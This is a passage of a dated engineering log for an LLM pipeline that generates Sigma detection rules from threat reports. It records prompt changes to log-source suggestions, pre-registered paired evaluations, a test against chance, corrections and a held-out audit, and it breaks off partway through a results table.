| In code, after the model answers — not a prompt edit | Changes exactly this field; a prompt edit could shift other answers (as Changes 9 and 22) |
| The generation prompt shows each suggestion with only the fields present (`process_creation/windows`, not `…/None`) | Nothing to copy |
Not changed: the prompt's table and example still say `sysmon` (the model may keep writing
it; code removes it). Indirect effect, disclosed: the taxonomy retrieval query is built
from the suggestion's fields, so it no longer contains "sysmon".

### Verification
Tests first, seen failing: **24 tests** (`tests/test_logsource_service.py`) — the rule
itself, placeholders (`-`, `none`, `n/a`…) not counted as a category, case-insensitive
matching, the input not modified, the analysis stage applying it, the generation prompt
showing only present fields and no flags, the committed list holding 73 pairs and being
reproducible from `data/sigma/rules` without the emerging-threats-only pairs. Plus 1 test
for the new diagnosis measure. Full suite **288 passed**.

### Measurement plan (fixed before the run)
Same 60 cases; arm `p2b_service`, `eval/results/p2b_service60.jsonl`; compared paired with
**`p2a_vocabulary60_r2.jsonl`** (the Phase 2 reference; runs are cumulative).
- Primary: the top suggestion's service equals the gold rule's (`diagnose_logsource.py`,
  "Change 25 measure") — **0 of 53** in the reference.
- Secondary: S3 had the rule copied the top suggestion verbatim (0 of 53); S3 paired; the
  2.1 buckets; how many suggestions are marked `service_to_confirm`.
- Expected, stated before the run: little or no change in S3 — in the reference run every
  rule with the right category and product already had the right service (11 of 11); the
  rule writer mostly ignores the suggestion's service. The change matters for step (c) and
  for what the analyst will see.

---

## 2026-09-25 — Change 25 measured (plan 2.2b)

`eval/results/p2b_service60.jsonl`, arm `p2b_service`, code `3be14d0` (Changes 22 + 24 + 25),
same 60 cases, 198.0 min, no relaunch, no manual step. **CITABLE**. Answers cut at the output
limit: **6 calls in 4 cases, all in the analysis stage** (`9a2d8b3e` cut on all 3 attempts →
the stage fell back to an empty analysis, the case was written and scored with 4 valid rules,
as Change 24 designed; `ad7085ac`, `32b5db62`, `7b544661` rescued by the retry).

### Pre-registered measures, against `p2a_vocabulary60_r2.jsonl` (paired)
| Measure | Before | After | Note |
|---|---|---|---|
| **Primary: top suggestion's service = gold's** | **0 / 53** | **51 / 58** | the change's purpose |
| S3 had the rule copied the top suggestion verbatim | 0 / 53 | **15 / 58** | the ceiling step (c) can aim at |
| S3 exact, paired (n = 53) | 11 | 8 | 3 lost, 0 gained; p = 0.25 |
| S1 valid first rule, paired (n = 60) | 53 | 58 | 5 gained, 0 lost; p = 0.062 |
| S4 / S5, paired | 0.190 / 0.239 | 0.151 / 0.212 | −0.039 / −0.026, CIs span zero |
| Seconds per case | 166.8 | 198.0 | +31, CI [−3, +69]; the loops (~350 s per cut attempt) |
| Rules per case | 3.67 | 4.20 | +0.53, CI [+0.12, +1.03] |
Buckets: overridden 3 → 6; right_suggested 18 → 18; followed_wrong 14 → 16. S3 per field:
category 18/53 → 18/58, product 22/53 → 30/58, service 33/53 → 36/58.

### The three S3 losses, inspected
- `f8e9aa1c`, `7b544661`: the top suggestion was right both days (`process_creation/windows`);
  today the rule writer wrote **`category: email`** — the attack-vector stage's telemetry was
  "email gateway logs" — a category no SigmaHQ rule uses (non-Sigma categories 1 → 3:
  `email` 2, `security` 1). The override pattern step (c) targets.
- `9aa27839` (gold `process_creation/linux`): the suggestion said `windows` both days; yesterday
  the rule writer corrected it to `linux`, today it followed `windows` and added `service: sshd`.
- Nothing shows the service change caused these; with one run and p = 0.25 they are not
  distinguishable from run-to-run variation. The expectation stated before the run ("little
  or no change in S3") held within noise, in the unfavourable direction.

### Finding: the analysis stage never proposes a log source without a category
0 suggestions were marked `service_to_confirm`: the analysis stage suggested a category-based
source every time. The 6 gold rules that are defined by a service (`windows`/`security` 3,
`http`, `globalprotect`, `sslvpnd`) all got category suggestions (e.g. `process_creation/windows`
for a Windows Security rule), so their service was removed — the 7 remaining service misses.
Likely cause, not shown: the analysis prompt's reference table lists only category-based
sources. Recorded in the plan's Inbox; not in the agreed order.

### Status
Plan 2.2b done. `p2b_service60.jsonl` is the reference for step (c).

---

## 2026-09-25 — Change 26 (plan 2.2, step c): the generation prompt recommends the analysis stage's log source for the first rule

### Motivation
Defect 11. After Change 25 the rule writer still overrode a correct top suggestion in 6 of 58
cases (2 of them by inventing `category: email` from the attack vector's "email gateway logs"),
and the first rule used the top suggestion's log source in only **24 of 58**. Mechanism
(2.1): the prompt's attack-vector section says "anchor at least ONE rule on this"; rule 2 made
an initial-access rule MANDATORY with "the telemetry where that traffic is observed"; the
analysis suggestion sat inside the Sysmon reference block.

### Principle (user, 2026-09-25)
"I don't want things hardcoded … I want them to think." Code does **not** set, rewrite or
reorder a rule's log source — a rule's detection fields belong to its log source, so forcing
the field would raise S3 without a better rule. The model decides; code only records.

### Design
| Decision | Why |
|---|---|
| New prompt section right after the attack vector: "Log Source for the First Rule (recommended by the analysis stage)" — the top suggestion as YAML, with its confidence and reasoning | Precedence by position and form; the reasoning lets the model weigh it |
| Instruction 1: the first rule *should* use it, **unless the evidence shows that log source cannot observe the behaviour** — then choose the one that can and **say why in the rule's `description`** | The model thinks; a departure is explained (also what the analyst will read) |
| Rule 2 keeps the attack-vector rule, adds "This rule does not have to be the first rule" | The initial-access rule and the coverage check stay; the conflict with instruction 1 goes |
| The analyst's confirmation (`user_confirmed`) replaces the suggestion in that section | The assistant flow |
| Unchanged: the suggestion list in the reference block; the coverage check; no enforcement | One change |

### Verification
Tests first, seen failing: **10 tests** (`tests/test_first_rule_logsource.py`) — the block's
YAML, confidence and reasoning; a category-less source keeps its service; internal flags not
shown; the analyst's confirmation wins; no suggestion said plainly; the section sits between
the attack vector and the payload signatures; instruction 1's escape clause and explanation;
rule 2 not necessarily first; the generation stage's real prompt carries it. Plus 1 test for
the new diagnosis measure. Full suite **298 passed**.

### Measurement plan (fixed before the run)
Same 60 cases; arm `p2c_first_rule`, `eval/results/p2c_first_rule60.jsonl`; paired against
**`p2b_service60.jsonl`**.
- Primary: the first rule's log source equals the top suggestion (`diagnose_logsource.py`,
  "Change 26 measure") — **24 of 58** in the reference.
- Secondary: S3 paired (reference 8 of 58; the ceiling if the first rule always followed the
  suggestion is 15 of 58); the overridden bucket (6); S1, S4, S5; rules per case; how many
  rules state a reason for departing (read by hand, not scored).
- Expectation, stated before the run: compliance up; S3 up at most to ~15; the web bias
  remains (the analysis suggests web in 10 cases) — step (d).

---

## 2026-09-25 — Change 26 measured (plan 2.2, step c)

`eval/results/p2c_first_rule60.jsonl`, arm `p2c_first_rule`, code `469f8a0` (Changes 22 + 24 +
25 + 26), same 60 cases, 202.6 min, no relaunch, no manual step. **CITABLE**. Answers cut at
the output limit: 7 calls in 5 cases, **all in the analysis stage** (13 of 13 over two runs).

### Pre-registered measures, against `p2b_service60.jsonl` (paired)
| Measure | Before | After | Note |
|---|---|---|---|
| **Primary: first rule's log source = top suggestion** | **24 / 58** | **44 / 57** | the change's purpose |
| S3 exact, paired (n = 56) | 9 | **14** | 5 gained, 0 lost; exact McNemar p = 0.062 |
| S5 detection F1, paired (n = 54) | 0.210 | **0.285** | **+0.075, 95% CI [+0.008, +0.146]** — the first quality interval to exclude zero |
| S4 ATT&CK F1, paired (n = 37) | 0.111 | 0.105 | −0.006, CI [−0.018, 0.000]; 36 of 37 unchanged |
| S1 valid first rule | 58 | 57 | p = 1.0 |
| Tokens / seconds per case | — | — | no difference |
Buckets: overridden 6 → 2; wrong_elsewhere 7 → 1; followed_wrong 16 → 21; right_suggested
18 → 22. Categories no SigmaHQ rule uses: 3 → 0. S3 had the rule copied the suggestion:
16/57 — the rule writer (14/57) is now close to the ceiling the suggestion sets.

### Cumulative, against baseline v2 (not pre-registered as a test)
S3 paired **7 → 14 of 55, 7 gained, 0 lost, exact McNemar p = 0.016**; S5 +0.070, CI [+0.004,
+0.143]; S4 −0.031, CI spans zero. **Caveat:** Phase 2 has now run four paired comparisons
(Changes 22, 25, 26, and this cumulative one); under a Bonferroni-style correction for four
tests the threshold is 0.0125, which 0.016 does not pass. Strong, one-directional (no case
lost), not conclusive on its own.

### Is S3 above chance yet? — not shown
Unpaired S3 is 14/57 = 0.246 against a null of 0.173 (≈ 9.9 of 57 expected). No committed
tool tests one file against the null; a one-sample exact binomial test is needed before the
Phase 2 exit decision (plan).

### The departures (12 first rules not on the suggestion), read by hand
- **0 of 12 explain the departure** in the description, as instruction 1 asked (keyword
  search plus reading). This model does not follow the "say why" part as phrased.
- 6: an initial-access web rule first despite a `process_creation` suggestion — the
  attack-vector pull remains (step d).
- 5: web suggestions whose **product is "linux-windows/apache-iis"** — the analysis prompt's
  reference-table cell copied into the field; no gold web rule has a product (step 2.6).
- 1: `firewall/-` → `firewall/fortios`.

### Reading
- Precedence by prompt works: the first rule now follows the analysis stage in 44 of 57
  cases, overrides nearly vanish, and S3 rises with no case lost. Nothing is enforced.
- Detection fields improve (S5) — plausible, not shown: a rule written for the recommended
  log source picks fields from that log source.
- S3 is now limited by the **suggestion** (ceiling 16/57): the remaining gains have to come
  from the analysis stage (steps d, 2.6).

### Status
Plan 2.2 done. `p2c_first_rule60.jsonl` is the reference for step (d).

---

## 2026-09-25 — Housekeeping H7: the unused `LOG_SOURCE_SUGGESTION` prompt removed

Approved by the user in the Inbox triage. The prompt (72 lines, `backend/pipeline/prompts.py`)
was referenced nowhere — the analysis stage uses `COMBINED_ANALYSIS` — and carried its own
reference table with `sysmon` as the service for every Windows category. Removed after the
step (c) run finished, so no run spans the change; it cannot affect behaviour (never called).
Full suite 298 passed.

---

## 2026-09-25 — Change 27 (plan 2.3, step d): the attack-vector prompt's web bias (code done; not yet run)

### Motivation
After Change 26 the first rule follows the analysis stage, so the remaining S3 gains depend on
the suggestions, which follow the attack-vector stage. That stage labelled **18 of 46** non-web
cases with web telemetry (`p2c_first_rule60.jsonl`). Read by hand: some are genuine web
exploits whose gold rule detects the host follow-up (e.g. WSUS, CVE-2025-59287), but **4 of the
18 vectors contain Example A's text** — "Pandemic Registry Key", a Windows implant, became
"Unauthenticated HTTP POST to /saml/login with oversized/malformed SAMLRequest"; a browser
exploit became "HTTP POST to browser". Causes in the prompt: two of three worked examples were
web exploits; Example A was written from one real past case (Citrix, `NSC_TASS` — the rule in
`data/saved_rules.json`); the inline examples led with the same SAML request; and
`primary_telemetry` was "where the initial exploit would be visible", even for reports that
describe no exploit.

### Design — prompt only, the model still decides (user, 2026-09-25)
| Edit | Why |
|---|---|
| Example A replaced by **malware delivered by email, seen on the host** (ISO → LNK → rundll32 → DLL → Run key; invented names `Remit_8841.iso`, `qx7loader.dll`, `QxUpdate`) | Examples now 1 web (B, unchanged), 2 host (A, C); the most-copied real-case text is gone |
| `primary_telemetry` = "where the attacker activity this text describes would be most directly visible" — for an exploit of a network service, where the request arrives; for malware, intrusion or host activity, usually host telemetry; "decide from what the text actually describes" | The old definition forced an "initial exploit" onto every report |
| `initial_access_vector`: if the text does not say how the attacker got in, describe the first action it does describe — "never invent a network request the text does not mention" | "HTTP POST to browser" |
| Inline examples: the SAML request → "user opens a LNK file from an ISO email attachment"; pattern example `SAMLRequest=asdf` → `-enc JAB` | Same imbalance in miniature |
| Probe markers: `email_iso_lnk` group added (`remit_8841`, `qx7loader`, `qxupdate`); the old `saml` group kept to count residual copying | Copying of the new example is measured the same way |
Unchanged: Example B (web) and C (local), the 13-label vocabulary, every other stage.

### Verification
Tests first, seen failing (6 of 7): **7 tests** (`tests/test_attack_vector_prompt.py`) — the
real-case strings are gone; the examples are 1 web and 2 host; every example is valid JSON with
all 15 fields; one example has no network exploit (email, host telemetry); the new
`primary_telemetry` definition; the "never invent" clause; the markers cover the new example.
Full suite **305 passed**. Not run on the Spark (user: no run tonight).

### Measurement plan (fixed before the run)
Same 60 cases; arm `p2d_web_bias`, `eval/results/p2d_web_bias60.jsonl`; paired against
**`p2c_first_rule60.jsonl`**.
- Primary: non-web gold cases whose attack-vector telemetry is web (`diagnose_logsource.py`,
  "attack-vector telemetry web") — **18 of 46** in the reference.
- Secondary: example text copied into the recorded attack vector (a committed counter over the
  rows, to be written and run on the reference file **before** the run — plan); analysis top
  suggestion web (10); rule web (16); S3 paired (reference 14/57); the buckets; S1, S4, S5.
- Risk stated before the run: genuine web exploits could lose their web label; the web gold
  cases (webserver/proxy, 11 of 57) are watched separately for losses.

---

## 2026-09-26 — A committed counter for copied example text, run before Change 27's run

`eval/count_example_copies.py` (7 offline tests, `tests/test_count_example_copies.py`,
written first; full suite 312 passed). It applies the defect-15 criterion
(`probe_attack_vector.leaked_markers`: an invented example-only marker present in the output
and absent from the input) to a finished run's recorded attack vectors, offline. Input = the
case's extracted text (preprocessed from the snapshots) plus the bodies of the GitHub files the
PoC stage fetched — a superset of what the stage saw, so the count is a **lower bound**.
"In the vector itself" = initial access vector, entry point, attacker-controlled input, payload
signatures; "anywhere" also includes the incidental list and the reasoning.

### Before Change 27 (the pre-registered secondary measure's reference)
| Run | Copied anywhere | In the vector itself |
|---|---|---|
| `baseline60_v2.jsonl` | 11 of 60 (`saml` 6, `websocket_nginx` 8) | **4** (all `saml`) |
| `p2c_first_rule60.jsonl` (reference for step d) | 10 of 60 (`saml` 6, `websocket_nginx` 6) | **4** (all `saml`) |
The same four cases both times: `f6a711f3`, `47e0852a` (with the example's `NSC_TASS` cookie),
`29fd07fc`, `a1507d71` (the rootkit report). **Cross-check:** the defect-15 probe, a different
method (it reruns the stage and keeps the exact model input), measured 4 of 60 "in the vector
itself" after Change 12 — the same figure.

---

## 2026-09-26 — S3 tested against chance: a committed one-sample test (eval only; written during the step (d) run)

### Why
Phase 2's exit criterion is "S3 significantly above the null baseline (0.173)". Paired tests
compare two runs; nothing tested one run against chance. Written while the step (d) run was in
progress — measurement code only (`eval/summarise.py`), no pipeline file touched.

### Design (fixed before looking at any number)
- **Exact binomial test, one-sided** ("is S3 above 0.173?"), alpha 0.05, plus a 95% **Wilson**
  interval; standard library only (`math.comb`). The null is treated as fixed (it is measured
  over many mismatched gold pairs, Change 4) — disclosed.
- **Pre-registered use:** applied **once, to the final Phase 2 run**, for the exit decision.
  Values on earlier runs are descriptive (testing every run would reintroduce the
  multiple-comparison problem).
- The summariser prints, under S3: k/n, the Wilson interval, the p-value, and the smallest k
  that would give p < 0.05 at this n.

### Verification
Tests first, seen failing: **10 tests** (`tests/test_chance_test.py`) — p-values and Wilson
intervals against anchors computed once with scipy (hard-coded; scipy is not a declared
dependency and is not imported), including 56/1024 by hand and the Wilson interval the
Chapter 6 notes already cite for baseline v1 (0.076–0.262, reproduced); the "needed k" helper;
the summary fields. Full suite **322 passed**.

### Descriptive values on the finished runs
| Run | S3 | 95% Wilson | one-sided p | p < 0.05 needs |
|---|---|---|---|---|
| baseline v1 | 8/55 | 0.076–0.262 | 0.758 | ≥ 15/55 |
| baseline v2 | 7/57 | 0.061–0.232 | 0.884 | ≥ 16/57 |
| Change 22 (`p2a…_r2`) | 11/53 | 0.120–0.335 | 0.304 | ≥ 15/53 |
| Change 25 (`p2b…`) | 9/58 | 0.084–0.269 | 0.693 | ≥ 16/58 |
| Change 26 (`p2c…`) | 14/57 | 0.152–0.371 | 0.104 | ≥ 16/57 |
S3 is **not yet shown to be above chance**; after Change 26 it is two first rules short of the
threshold at n = 57.

---

## 2026-09-26 — Correction: two "non-web gold" denominators were copied, not read from the tool

Found while measuring Change 27. `diagnose_logsource.py` counts "web labels when the gold rule
is not a web rule" over the cases whose **first rule parses** (S3 is scored), so the
denominator changes from run to run. Two entries reused baseline v2's figure (46) instead of
the tool's output:
| Entry | Written | Tool output |
|---|---|---|
| "Change 22 measured" — "non-web gold cases: v2 46, now 46" | now 46 | **now 44** (`p2a_vocabulary60_r2.jsonl`) |
| "Change 27 … (code done)" — reference "18 of 46" | 18 of 46 | **18 of 48** (`p2c_first_rule60.jsonl`) |
The numerators (16, 18, 11, 18) are right, and no conclusion changes. The same two figures are
corrected in the plan (2.2a, 2.3) and the Chapter 6 notes (§6.4.3). From now on, every
denominator is quoted from the tool's output.

---

## 2026-09-26 — Change 27 measured (plan 2.3, step d)

`eval/results/p2d_web_bias60.jsonl`, arm `p2d_web_bias`, code `17c448c` (Changes 22 + 24 + 25 +
26 + 27), same 60 cases, 184.8 min, no relaunch, no manual step. No pipeline or harness file
changed during the run (`git diff 17c448c HEAD -- backend/ eval/run_eval.py
eval/run_resilient.py` is empty). **CITABLE.** Answers cut at the output limit: 6 calls in 2
cases, **both in the analysis stage** (`9a2d8b3e` again, 3 of 3; `a35c97c8`, 3 of 3 — its first
rule still scored S3 without a suggestion).

### Pre-registered measures, against `p2c_first_rule60.jsonl`
| Measure | Before | After | Tool |
|---|---|---|---|
| **Primary: attack-vector telemetry web, non-web gold** | **18 / 48** | **14 / 45** | `diagnose_logsource.py` |
| Example text copied into the vector itself | 4 / 60 (all old Example A, `saml`) | **2 / 60 (both the new Example A, `email_iso_lnk`)** | `count_example_copies.py` |
| Example text copied anywhere in the vector record | 10 / 60 (`saml` 6, `websocket_nginx` 6) | 7 / 60 (`websocket_nginx` 5, `email_iso_lnk` 2, `saml` 0) | same |
| Analysis top suggestion web, non-web gold | 10 / 48 | 7 / 45 | `diagnose_logsource.py` |
| Generated first rule web, non-web gold | 16 / 48 | **8 / 45** | same |
| S3 exact, paired (n = 54) | 13 | 13 | 2 gained, 2 lost; exact McNemar p = 1.0 |
| S1 valid first rule, paired (n = 60) | 57 | 56 | p = 1.0 |
| S4 ATT&CK F1, paired (n = 35) | 0.119 | 0.167 | +0.048, 95% CI [−0.029, +0.133] |
| S5 detection F1, paired (n = 52) | 0.291 | 0.287 | −0.004, 95% CI [−0.076, +0.067] |
| Tokens / seconds per case | — | — | no difference (CIs span zero) |
Buckets: right_suggested 22 → 22; right_rescued 0 → 1; overridden 2 → 0; ranked_low 11 → 10;
followed_wrong 21 → 20; wrong_elsewhere 1 → 3. Change 26's measure (first rule = top
suggestion) 44/57 → 47/56. Post-hoc (not pre-registered): the suggestion's ceiling (S3 had
the rule copied it) 16/57 → 11/56; one first rule uses a category no SigmaHQ rule uses
(`security`).
**Stated risk (web gold cases watched for losses): did not occur** (read case by case, not
from a committed tool): the 9 `webserver` gold cases kept web telemetry in both runs; the 2
`proxy` gold cases moved from `network_ids` to host labels (their rules were already
`process_creation`); none of the 11 web gold cases scored S3 in either run.

### Read case by case (post-hoc; not from a committed tool — the counts below are readings)
- **Half of the primary drop is the denominator.** Across all 60 rows the telemetry changed
  between web and non-web in 4 cases: 3 left web (`24c4d154`, `29fd07fc`, `47e0852a`), 1 became
  web (`c5a178bf`, a gold rule without a category). The other −2 are two web-labelled cases
  whose first rule no longer parses (`846b866e`, `a62298a3`), so they left the count. The
  tool's 18/48 → 14/45 compares different case sets — the same trap as unpaired means.
- **The 2 S3 gains are 2 of the 3 relabelled cases** (`24c4d154`, `29fd07fc`: web →
  `process_creation`, now right). `29fd07fc` was one of the 4 cases carrying the old SAML
  example text.
- **The 2 S3 losses are the new definition at work, not copying**: Kapeka (`64a871dd`) and
  TidePool (`7b544661`) — "a dropper drops a DLL" → telemetry `file_event`; the analysis and the
  rule followed; the gold rule is `process_creation`. A defensible reading of "where the
  activity is most directly visible" that the gold does not share.
- **The new example is copied into look-alike reports.** Qakbot (`0033cf83`) and Emotet LNK
  (`1f32d820`): the vector's initial access is the example's sentence word for word ("User
  opens a LNK file from an ISO email attachment, which executes rundll32.exe to load a
  malicious DLL"), and the invented `qx7loader.dll` / `QxUpdate` appear **in the generated
  rules of both cases** — detection strings for files that do not exist. In the reference run
  the old example's strings (`/saml/login`, `SAMLRequest`, `NSC_TASS`) were in the generated
  rules of 4 cases (`f6a711f3`, `47e0852a`, `29fd07fc`, `a1507d71`). Both cases' S3 was right,
  so S3 does not see it.
- The parse changes (2 first rules now parse, 3 no longer do) are YAML-level and in different
  cases; S1 p = 1.0 — run-to-run variation, recorded because S2–S5 are computed only on rules
  that parse.

### Cumulative, against baseline v2 (not pre-registered as a test)
S3 paired 6 → 13 of 55 (8 gained, 1 lost), exact McNemar p = 0.039; S5 +0.066, CI [−0.027,
+0.164]; S4 0.000. This is Phase 2's fifth paired comparison (Bonferroni-style threshold
0.01): not conclusive. After Change 26 the same comparison gave 7 → 14, p = 0.016, and S5's
interval excluded zero; it no longer does.
S3 against chance (descriptive; the test is pre-registered for the final Phase 2 run only):
13/56, 95% Wilson [0.141, 0.358], one-sided p = 0.160; p < 0.05 needs ≥ 16/56.

### Reading
- Change 27 did what an edit to the examples can do for the vector: the old real-case text is
  gone from every vector (in-vector `saml` 4 → 0), and first rules on web telemetry for non-web
  gold halved (16 → 8), with no web gold case lost.
- **S3 did not move** (13 = 13). The attack-vector web bias is no longer what limits S3; the
  analysis suggestion is (category, and the `product` of web suggestions —
  "linux-windows/apache-iis" in `20c6ed1c` and `0d0d9a8a`) — plan 2.6.
- **Defect 15 moved, it did not go away.** With this model, a concrete worked example is copied
  into answers for reports that resemble it; replacing the example changed *which* reports
  (web exploits → email malware) and how many (4 → 2), and the copied names still reach rules.
  Stays open.

### Limitations to disclose
- The primary measure and its web-label siblings are counted over cases whose first rule
  parses, so their denominators differ between runs; they are reported as counts, not tested
  paired (as for Change 22). A paired, all-rows version would need a committed tool.
- Copies into generated rules were found with a one-off search; not a committed measure.

### Status
Plan 2.3 done. Next: 2.6 (plan order). Open for the user: whether and when to treat defect 15
at its cause (options in the plan).

---

## 2026-09-26 — Change 28 (plan 2.6): the analysis prompt's log-source table is generated from SigmaHQ's rules (code done; run next)

### Motivation
After Change 27 the web bias no longer limits S3; the analysis stage's suggestion does. Its
reference table was hand-written: 13 rows, "Product" cells that mixed product and service
(`windows/sysmon`, `linux-windows/apache-iis`, `aws/azure/gcp`), and **no log source without a
category** — so gold rules defined by a service (Windows Security, zeek/http) were never
suggested (0 of 5 in these 60 cases). In the step (d) run, **19 top suggestions are not a log
source SigmaHQ uses, and all 19 come from those cells** (read case by case: 16
`webserver` + "linux-windows/apache-iis" verbatim, 1 `webserver` + "linux", 2 with `sysmon` as
the product). No SigmaHQ web rule has a product.

### Design (user, 2026-09-26: complete table; the model still chooses)
- **Generated, not written**: `scripts/build_sigma_logsource_table.py` →
  `backend/pipeline/sigma_logsource_table.json` (committed; SigmaHQ commit `dc3880459`). Built
  from `data/sigma/rules` — the rules the retrieval index uses — **never
  `rules-emerging-threats`, which holds the gold rules (checked: 0 of 437 manifest rule ids are
  in the main set)**. Same loader as Change 25's known-services list; a test pins that the
  table's service rows are exactly that list.
- **Complete**: all **35 categories** (with the products their rules use; "(none)" where the
  rules carry no product) and all **75 sources without a category** (product + service), each
  with the 5 fields its rules match on most (modifiers stripped). No threshold (user: include
  the one-rule sources). Rows alphabetical, so order says nothing about frequency; no counts.
- **Prompt, Part 3**: the two forms of a Sigma log source explained in general terms
  (category + product with no service / product + service without a category) — no single
  example pair to copy (the defect-15 lesson) — then the two tables; "write the names as they
  appear; '(none)' means leave that field empty". The output example's suggestion now has
  `"service": null`, and `logsource_primary` reads "process_access / windows" (was
  "process_access (Sysmon Event ID 10)"; free text, nothing parses it).
- **`on_table(suggestion, table)`** (spec check, `sigma_logsource.py`): used to measure only;
  nothing is enforced. Available to Phase 3.5's quality guard.
- Size: the tables are ~6,600 characters against ~1,000 before (an estimated ~1,400 more
  prompt tokens per analysis call — to be measured by the run's token counts).
Unchanged: every other stage and prompt, Change 25's normalisation, Change 26's first-rule
section.

### Verification
Tests first, seen failing: **31 tests** (`tests/test_logsource_table.py`) — building from a
fixture rule set (products per category, "no product" kept as such, the service form,
category rules naming a service listed under the category only, fields without modifiers
ranked by use and capped, keyword detections, unreadable files, alphabetical order);
rendering; `on_table` in both forms (11 cases, incl. the invented product); the committed
table (35 categories, `webserver`/`proxy` without product, Windows Security / zeek/http /
CloudTrail present, fortios/sslvpnd absent) and its equality with a fresh build; the prompt
(old cells gone, both tables in, both forms explained, example without service or Sysmon); the
stage puts the committed tables in its prompt (stub client, no LLM).
A new committed measure, **`eval/compare_suggestions.py`** (9 tests,
`tests/test_compare_suggestions.py`): the top suggestion against the gold log source over
**all rows** — gold from `eval/manifest.jsonl`, so a case counts whether or not its first rule
parses (avoids this morning's denominator trap), paired, exact McNemar. Full suite **362
passed**.

### Measurement plan (fixed before the run)
Same 60 cases; arm `p2e_table`, `eval/results/p2e_table60.jsonl`; paired against
**`p2d_web_bias60.jsonl`**. Reference values computed before the run with the committed tool:
| Measure (`compare_suggestions.py`, all 60 rows) | Reference (step d) |
|---|---|
| **Primary: top suggestion = gold log source** | **13 / 60** |
| Top suggestion on the table | 39 / 60 |
| Top suggestion without a category | 0 |
| No suggestion at all | 2 |
| = gold, gold defined by a service | 0 / 5 |
| = gold, web gold (webserver/proxy) | 0 / 12 |
| = gold, other category gold | 13 / 43 |
Secondary: S3 paired (`compare_runs.py`; reference 13 of 56 scored); Change 26's measure
(first rule = top suggestion, 47/56); the buckets; S1, S4, S5; tokens and seconds (expected to
rise with the longer prompt); answers cut at the limit.
**Reachable, not predicted:** 4 of the 5 service-based gold rules are on the table
(`fortios`/`sslvpnd` is emerging-threats only, so the table cannot offer it).
**Risks stated before the run:** (1) a longer table could dilute attention or pull
suggestions toward rare sources — watched as losses among "other category" gold (13); (2)
service-based suggestions could replace a correct category — watched via "without a
category" and the losses; (3) the new fields column could change what generation writes (S5).

---

## 2026-09-26 — The copy counter now counts copies that reach the generated rules (eval only; written during the Change 28 run)

For the shared defect-15 run (plan), before its changes are written. `eval/count_example_copies.py`
gains **`in_rules`**: an example marker in the case's generated rules and absent from its input
(the same criterion). 6 new tests, written first (`tests/test_count_example_copies.py`, 13 in
all); full suite **368 passed**. No pipeline file touched.
**Why retrieval is not a source:** generation also reads retrieved documents, so a marker in a
rule could in principle come from one. `--check-retrieval` (committed) scans the local
retrieval collections: **no marker in any of them** (sigma_rules 3,104 documents, mitre_attack
691, cwe_kb 944, sigma_taxonomy 332, sysmon_info 18; run 2026-09-26). A marker in a rule that is
absent from the input can only have come from the prompt's examples.

| Run | In the vector itself | In the generated rules |
|---|---|---|
| `baseline60_v2.jsonl` | 4 (`saml`) | **4** — the same 4 cases |
| `p2c_first_rule60.jsonl` | 4 (`saml`) | **4** — the same 4 cases |
| `p2d_web_bias60.jsonl` | 2 (`email_iso_lnk`) | **2** — the same 2 cases |
This reproduces the one-off search in "Change 27 measured" (now citable) and adds a finding:
**every example copied into the vector also reached the rules** (10 of 10 case-runs). The
attack vector feeds generation, so an invented string there becomes a detection string.

---

## 2026-09-26 — Audit: does anything steer results toward the answers? Held-out confirmation added (plan 2.9); the chance test moves to it

### The audit (user's question: "none of this is hard-coding the results?")
- **The pipeline cannot see the gold.** No file under `backend/` reads the manifest, `eval/`, or
  `rules-emerging-threats` (searched). Everything the pipeline reads — the retrieval index,
  Change 25's service list, Change 28's table — comes from `data/sigma/rules`, which holds **0
  of the 437** manifest rule ids.
- **Nothing is chosen per case.** Change 28's table is complete and generated; no row was
  added because a test case needed it.
- **Where code changes a model answer** (all of Phase 1–2; checked in `stage_generate.py`,
  `stage_review.py`, `orchestrator.py`, `stage_analysis.py`):
  | Change | What code does | Scored? |
  |---|---|---|
  | 8 | routes a bare URL to rule generation instead of asking the intent classifier | routing, not rule content |
  | 9 | replaces invalid rule ids | ids are not scored |
  | 24 | stops an answer at 16,384 tokens | bounds time; the cut answer is scored as a failure |
  | 25 | drops `service` from a suggestion that has a category (Sigma's convention; user's rule; value kept in `service_dropped`) | acts on the suggestion, not the rule — the rule writer still chooses its log source |
  Changes 22, 26, 27, 28 are prompt or context only (22's label → category translation is a
  fixed vocabulary map, written once, not per case). Checks that only report back: pySigma
  validation and the ATT&CK tactic check (`stage_review.py`) produce issues that go to the
  review model or trigger a regeneration — the model makes the fix; code edits no tag or
  detection.
- **The real risk is not hard-coding but tuning to the test set.** Every Phase 2 change was
  found by reading failures in the same 60 cases (seed 0) it was then measured on. The fixes
  are general, but gains measured on the cases that motivated them can be optimistic.

### Held-out confirmation (plan 2.9; user, 2026-09-26)
After the last run on the 60 tuning cases: 60 new cases, drawn by a committed script
(stratified, seed 0) from the **242 corpus cases that appear in no result file** (61 distinct
cases have ever been run, across 23 result files; a new seed alone would share 13–15 of the
60). The case list is committed before any run on it; no one reads held-out outputs and no
pipeline file changes until both runs are done. Runs: the final Phase 2 pipeline, and baseline
v2's code (`5627e91`, to be confirmed) on the same cases, for a paired before/after on unseen
cases. Page snapshots exist for all 242 (checked); PoC GitHub snapshots to be checked at
preflight.

### Revision of a pre-registration (made before any held-out result exists)
"S3 tested against chance" (this log, 2026-09-26) pre-registered the one-sided binomial test
for **"the final Phase 2 run"**. It is revised to: applied **once, to the final pipeline's
held-out run** (2.9). Reason: the final run on the 60 would be on the cases the changes were
tuned on. The test, its alpha (0.05), its null (0.173) and its one-sidedness are unchanged; the
value on the last tuning run is reported descriptively, like every earlier one.

---

## 2026-09-26 — Change 28 measured (plan 2.6): the suggestions improve; the rule writer adds its own product

`eval/results/p2e_table60.jsonl`, arm `p2e_table`, code `c190477` (Changes 22 + 24–28), same 60
cases, 160.8 min, no relaunch, no manual step; no pipeline or harness file changed during the
run. **CITABLE.** Answers cut at the limit: 1 call in 1 case (`e710a880`, rescued by the retry).

### Pre-registered measures, against `p2d_web_bias60.jsonl`
| Measure (`compare_suggestions.py`, all 60 rows, paired) | Before | After | Test |
|---|---|---|---|
| **Primary: top suggestion = gold log source** | **13** | **23** | 12 gained, 2 lost; **exact McNemar p = 0.013** |
| Top suggestion on the table | 39 | 59 | 21 gained, 1 lost; p < 0.001 |
| Top suggestion without a category | 0 | 0 | — |
| No suggestion at all | 2 | 1 | — |
| = gold, gold defined by a service (5) | 0 | 0 | — |
| = gold, web gold (12) | 0 | **9** | — |
| = gold, other category gold (43) | 13 | 14 | — |
| Measure (`compare_runs.py`, paired) | Before | After | Test |
|---|---|---|---|
